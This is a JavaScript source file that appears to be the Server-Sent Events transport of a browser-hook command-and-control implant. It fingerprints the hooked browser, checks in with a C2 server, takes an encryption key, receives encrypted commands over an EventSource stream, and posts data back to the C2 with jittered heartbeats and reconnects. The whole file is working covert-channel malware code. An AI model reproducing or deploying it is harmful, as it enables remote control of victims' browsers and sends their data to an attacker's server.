/**
 * sse.js - Server-Sent Events C2 channel.
 * Receive: SSE stream from C2 (GET /sse/{session_id}).
 * Send: fetch POST to /api/hook/msg.
 * Inherits AES-GCM encryption from Channel base.
 */

class SSEChannel extends Channel {
  constructor(c2Base, fingerprint, opts = {}) {
    super(opts);
    this._c2Base = c2Base.replace(/\/+$/, '');
    this._fingerprint = fingerprint;
    this._evtSource = null;
    this._intentionalClose = false;
    this._reconnectDelay = 2000;
    this._maxReconnectDelay = 60000;
    this._reconnectTimer = null;
    this._heartbeatId = null;
  }

  async connect() {
    this._intentionalClose = false;
    await this._checkin();
    this._openStream();
  }

  /**
   * Initial checkin via POST. C2 returns session config + encryption key.
   */
  async _checkin() {
    const resp = await fetch(this._c2Base + '/api/hook/msg', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        type: 'checkin',
        data: { fingerprint: this._fingerprint }
      })
    });

    if (!resp.ok) throw new Error('SSE checkin failed: ' + resp.status);

    const msg = await resp.json();
    if (msg.type === 'config' && msg.key) {
      const keyBytes = Uint8Array.from(atob(msg.key), c => c.charCodeAt(0));
      await this._importKey(keyBytes);
      this._sessionId = msg.sid || null;
      if (msg.config) this._dispatch({ type: 'config', data: msg.config });
    }
  }

  /**
   * Open SSE stream for receiving C2 messages.
   */
  _openStream() {
    if (this._evtSource) {
      this._evtSource.close();
      this._evtSource = null;
    }

    this._evtSource = new EventSource(this._c2Base + '/sse?t=' + encodeURIComponent(this._sessionId));

    this._evtSource.onopen = () => {
      this._connected = true;
      this._reconnectDelay = 2000;
      this._startHeartbeat();
      this._flushQueue();
    };

    this._evtSource.onmessage = async (event) => {
      try {
        await this._handleIncoming(event.data);
      } catch (_) {}
    };

    // Named event for encrypted binary payloads (base64-encoded)
    this._evtSource.addEventListener('enc', async (event) => {
      try {
        const raw = Uint8Array.from(atob(event.data), c => c.charCodeAt(0));
        const parsed = await this._parsePayload(raw);
        this._dispatch(parsed);
      } catch (_) {}
    });

    this._evtSource.onerror = () => {
      this._connected = false;
      this._stopHeartbeat();
      if (this._evtSource) {
        this._evtSource.close();
        this._evtSource = null;
      }
      if (!this._intentionalClose) {
        this._scheduleReconnect();
      }
    };
  }

  async _handleIncoming(data) {
    const parsed = await this._parsePayload(data);
    this._dispatch(parsed);
  }

  /**
   * Send data to C2 via fetch POST.
   */
  async _transmit(payload) {
    const body = payload instanceof ArrayBuffer || payload instanceof Uint8Array
      ? this._toBase64(payload)
      : payload;

    const resp = await fetch(this._c2Base + '/api/hook/msg', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        sid: this._sessionId,
        enc: payload instanceof ArrayBuffer || payload instanceof Uint8Array,
        payload: body
      })
    });

    if (!resp.ok) throw new Error('SSE send failed: ' + resp.status);
  }

  _toBase64(data) {
    const bytes = data instanceof Uint8Array ? data : new Uint8Array(data);
    let binary = '';
    for (let i = 0; i < bytes.length; i++) {
      binary += String.fromCharCode(bytes[i]);
    }
    return btoa(binary);
  }

  _startHeartbeat() {
    this._stopHeartbeat();
    const tick = () => {
      if (!this._connected) return;
      this._sendHeartbeat();
      const delay = 30000 + Math.floor(Math.random() * 90000);
      this._heartbeatId = setTimeout(tick, delay);
    };
    const initial = 30000 + Math.floor(Math.random() * 90000);
    this._heartbeatId = setTimeout(tick, initial);
  }

  async _sendHeartbeat() {
    try {
      await this.send({
        type: 'heartbeat',
        sid: this._sessionId,
        data: { ts: Date.now() }
      });
    } catch (_) {}
  }

  _stopHeartbeat() {
    if (this._heartbeatId !== null) {
      clearTimeout(this._heartbeatId);
      this._heartbeatId = null;
    }
  }

  _scheduleReconnect() {
    if (this._reconnectTimer) clearTimeout(this._reconnectTimer);
    const jitter = Math.floor(Math.random() * this._reconnectDelay * 0.3);
    const delay = this._reconnectDelay + jitter;
    this._reconnectTimer = setTimeout(() => {
      this._reconnectDelay = Math.min(this._reconnectDelay * 2, this._maxReconnectDelay);
      this._openStream();
    }, delay);
  }

  disconnect() {
    this._intentionalClose = true;
    this._stopHeartbeat();
    if (this._reconnectTimer) {
      clearTimeout(this._reconnectTimer);
      this._reconnectTimer = null;
    }
    if (this._evtSource) {
      this._evtSource.close();
      this._evtSource = null;
    }
    super.disconnect();
  }

  clearSensitiveData() {
    this._encKey = null;
    this._sessionId = null;
    this._queue.length = 0;
  }
}

if (typeof module !== 'undefined' && module.exports) {
  module.exports = SSEChannel;
}
